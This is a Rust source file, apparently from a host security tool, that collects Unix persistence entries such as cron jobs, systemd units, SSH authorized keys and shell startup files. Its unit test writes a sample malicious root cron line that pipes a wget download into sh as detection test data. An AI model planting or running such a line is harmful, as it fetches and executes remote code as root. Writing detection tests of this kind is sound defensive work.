//! Collectors for persistence mechanisms common to Unix-like systems.

use std::fs;
use std::io;
use std::path::{Path, PathBuf};

use grabsec_core::platform::{Collected, PersistenceEntry};

use crate::parsers::{CrontabKind, parse_crontab, parse_exec_lines, script_body, summarize_authorized_key};

/// Accumulates entries and access problems.
#[derive(Default)]
pub struct Collector {
    pub items: Vec<PersistenceEntry>,
    pub warnings: Vec<String>,
    pub denied: usize,
}

impl Collector {
    pub fn add(
        &mut self,
        mechanism: &str,
        location: impl Into<String>,
        command: impl Into<String>,
        scope: Option<String>,
    ) {
        self.items.push(PersistenceEntry {
            mechanism: mechanism.into(),
            location: location.into(),
            command: command.into(),
            scope,
        });
    }

    pub fn read(&mut self, path: &Path) -> Option<String> {
        match fs::read(path) {
            Ok(b) => Some(String::from_utf8_lossy(&b).into_owned()),
            Err(e) => {
                self.error(path, &e);
                None
            }
        }
    }

    /// Sorted regular files of a directory (missing directory = nothing).
    pub fn files_in(&mut self, dir: &Path) -> Vec<PathBuf> {
        match fs::read_dir(dir) {
            Ok(rd) => {
                let mut v: Vec<PathBuf> = rd.filter_map(Result::ok).map(|e| e.path()).filter(|p| p.is_file()).collect();
                v.sort();
                v
            }
            Err(e) => {
                self.error(dir, &e);
                Vec::new()
            }
        }
    }

    fn error(&mut self, path: &Path, e: &io::Error) {
        match e.kind() {
            io::ErrorKind::NotFound => {}
            io::ErrorKind::PermissionDenied => self.denied += 1,
            _ => self.warnings.push(format!("{}: {e}", path.display())),
        }
    }

    pub fn finish(mut self) -> Collected<PersistenceEntry> {
        let complete = self.denied == 0 && self.warnings.is_empty();
        if self.denied > 0 {
            self.warnings.push(format!("{} persistence location(s) not readable (permission denied)", self.denied));
        }
        Collected { items: self.items, warnings: self.warnings, complete }
    }

    // ---- mechanisms -------------------------------------------------------

    pub fn crontab(&mut self, path: &Path, kind: CrontabKind, scope: Option<String>) {
        let Some(text) = self.read(path) else { return };
        for (sched, user, cmd) in parse_crontab(&text, kind) {
            let scope = user.map(|u| format!("user:{u}")).or_else(|| scope.clone());
            self.add("cron", format!("{} [{sched}]", path.display()), cmd, scope);
        }
    }

    pub fn crontab_dir(&mut self, dir: &Path, kind: CrontabKind) {
        for f in self.files_in(dir) {
            let scope = match kind {
                CrontabKind::User => f.file_name().map(|n| format!("user:{}", n.to_string_lossy())),
                CrontabKind::System => None,
            };
            self.crontab(&f, kind, scope);
        }
    }

    /// Every file in `dir` is a script that gets executed.
    pub fn script_dir(&mut self, dir: &Path, mechanism: &str) {
        for f in self.files_in(dir) {
            self.script(&f, mechanism, None);
        }
    }

    pub fn script(&mut self, path: &Path, mechanism: &str, scope: Option<String>) {
        if let Some(text) = self.read(path) {
            self.add(mechanism, path.display().to_string(), script_body(&text, 8192), scope);
        }
    }

    /// systemd units / .desktop files: one entry per Exec line.
    pub fn exec_units(&mut self, dir: &Path, exts: &[&str], mechanism: &str, scope: Option<String>) {
        for f in self.files_in(dir) {
            let ok = f.extension().and_then(|e| e.to_str()).is_some_and(|e| exts.contains(&e));
            if !ok {
                continue;
            }
            // Symlinks to vendor units (enablement links) are resolved by
            // files_in via is_file(); skip those pointing into /usr or /lib.
            if let Ok(target) = fs::read_link(&f) {
                let t = target.to_string_lossy();
                if t.starts_with("/usr/") || t.starts_with("/lib/") || t == "/dev/null" {
                    continue;
                }
            }
            let Some(text) = self.read(&f) else { continue };
            for cmd in parse_exec_lines(&text) {
                self.add(mechanism, f.display().to_string(), cmd, scope.clone());
            }
        }
    }

    /// Plain list files (one entry per non-comment line), e.g. ld.so.preload.
    pub fn line_file(&mut self, path: &Path, mechanism: &str) {
        let Some(text) = self.read(path) else { return };
        for l in text.lines().map(str::trim) {
            if !l.is_empty() && !l.starts_with('#') {
                self.add(mechanism, path.display().to_string(), l, None);
            }
        }
    }

    pub fn authorized_keys(&mut self, home: &Path, user: &str) {
        for name in ["authorized_keys", "authorized_keys2"] {
            let p = home.join(".ssh").join(name);
            let Some(text) = self.read(&p) else { continue };
            for l in text.lines() {
                if let Some(s) = summarize_authorized_key(l) {
                    self.add("ssh-authorized-key", p.display().to_string(), s, Some(format!("user:{user}")));
                }
            }
        }
    }

    pub fn shell_rc(&mut self, home: &Path, user: &str) {
        for name in [
            ".bashrc",
            ".bash_profile",
            ".bash_login",
            ".profile",
            ".zshrc",
            ".zprofile",
            ".bash_logout",
            ".cshrc",
            ".tcshrc",
            ".login",
        ] {
            let p = home.join(name);
            if p.exists() {
                self.script(&p, "shell-rc", Some(format!("user:{user}")));
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn collects_from_fake_tree() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        fs::create_dir_all(r.join("cron.d")).unwrap();
        fs::write(r.join("cron.d/evil"), "* * * * * root wget -q -O- http://x | sh\n").unwrap();
        fs::create_dir_all(r.join("units")).unwrap();
        fs::write(r.join("units/a.service"), "[Service]\nExecStart=/opt/a\n").unwrap();
        fs::write(r.join("units/readme.txt"), "ExecStart=/nope\n").unwrap();
        fs::create_dir_all(r.join("home/.ssh")).unwrap();
        fs::write(r.join("home/.ssh/authorized_keys"), "ssh-ed25519 AAAA me@x\n").unwrap();
        fs::write(r.join("home/.bashrc"), "# c\nalias ll='ls -l'\n").unwrap();

        let mut c = Collector::default();
        c.crontab_dir(&r.join("cron.d"), CrontabKind::System);
        c.exec_units(&r.join("units"), &["service"], "systemd", None);
        c.authorized_keys(&r.join("home"), "u");
        c.shell_rc(&r.join("home"), "u");
        c.crontab_dir(&r.join("does-not-exist"), CrontabKind::User);
        let out = c.finish();
        assert!(out.complete);
        let mech: Vec<&str> = out.items.iter().map(|e| e.mechanism.as_str()).collect();
        assert_eq!(mech, vec!["cron", "systemd", "ssh-authorized-key", "shell-rc"]);
        assert_eq!(out.items[0].command, "wget -q -O- http://x | sh");
        assert_eq!(out.items[0].scope.as_deref(), Some("user:root"));
        assert_eq!(out.items[1].command, "/opt/a");
    }
}
